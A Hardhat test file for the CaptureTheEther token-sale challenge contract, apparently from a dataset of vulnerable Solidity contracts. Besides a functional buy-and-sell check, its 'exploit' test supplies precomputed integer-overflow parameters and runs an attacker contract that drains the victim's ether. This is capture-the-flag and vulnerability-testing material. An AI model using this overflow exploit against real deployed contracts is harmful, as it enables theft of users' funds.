const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

function loadFactory(contractName) {
  const json = JSON.parse(
    fs.readFileSync(
      path.join(
        __dirname,
        "../../artifacts/contracts/dataset/arithmetic/tokensalechallenge.sol/" +
          contractName +
          ".json"
      )
    )
  );
  return { abi: json.abi, bytecode: json.bytecode };
}

describe("TokenSaleChallenge arithmetic vulnerability", function () {
  const ONE_ETHER = ethers.parseEther("1");

  // Overflow parameters for the CaptureTheEther token-sale challenge.
  // numTokens = floor(2^256 / 1e18) + 1, so numTokens * 1e18 mod 2^256 == VALUE.
  const OVERFLOW_TOKENS =
    115792089237316195423570985008687907853269984665640564039458n;
  const OVERFLOW_VALUE = 415992086870360064n; // 1e18 - (2^256 mod 1e18)

  async function deployVictim(deployer, playerAddr) {
    const { abi, bytecode } = loadFactory("TokenSaleChallenge");
    const F = new ethers.ContractFactory(abi, bytecode, deployer);
    const victim = await F.deploy(playerAddr, { value: ONE_ETHER });
    await victim.waitForDeployment();
    return victim;
  }

  it("functional check", async function () {
    const [deployer, user] = await ethers.getSigners();
    const victim = await deployVictim(deployer, await user.getAddress());

    // Honest user buys 1 token for exactly 1 ether.
    await expect(victim.connect(user).buy(1, { value: ONE_ETHER })).to.not.be
      .reverted;
    expect(await victim.balanceOf(await user.getAddress())).to.equal(1n);

    // ...and sells it back, receiving 1 ether.
    await expect(victim.connect(user).sell(1)).to.not.be.reverted;
    expect(await victim.balanceOf(await user.getAddress())).to.equal(0n);

    // Contract ends back with its initial 1 ether (minus nothing net).
    expect(await ethers.provider.getBalance(await victim.getAddress())).to.equal(
      ONE_ETHER
    );
  });

  it("exploit", async function () {
    const [deployer, attacker] = await ethers.getSigners();
    const victim = await deployVictim(deployer, await attacker.getAddress());

    const { abi, bytecode } = loadFactory("TokenSaleChallenge");
    void abi;
    void bytecode;

    const AttackF = await ethers.getContractFactory(
      "contracts/llm/tokensalechallenge_attack.sol:TokenSaleAttack",
      attacker
    );
    const atk = await AttackF.deploy(await victim.getAddress());
    await atk.waitForDeployment();

    const victimBalBefore = await ethers.provider.getBalance(
      await victim.getAddress()
    );
    expect(victimBalBefore).to.equal(ONE_ETHER);

    // Exploit: buy an overflowing amount of tokens for only ~0.416 ether,
    // then sell 1 token to extract a full 1 ether.
    await atk.attack(OVERFLOW_TOKENS, { value: OVERFLOW_VALUE });

    const atkBalAfter = await ethers.provider.getBalance(
      await atk.getAddress()
    );

    // The attacker contract spent OVERFLOW_VALUE (~0.416 ether) but now holds
    // more than that (received a full 1 ether from sell), i.e. net profit.
    expect(atkBalAfter).to.be.greaterThan(OVERFLOW_VALUE);

    // Victim has been drained below its initial 1 ether -> challenge complete.
    const victimBalAfter = await ethers.provider.getBalance(
      await victim.getAddress()
    );
    expect(victimBalAfter).to.be.lessThan(ONE_ETHER);
    expect(await victim.isComplete()).to.equal(true);
  });
});
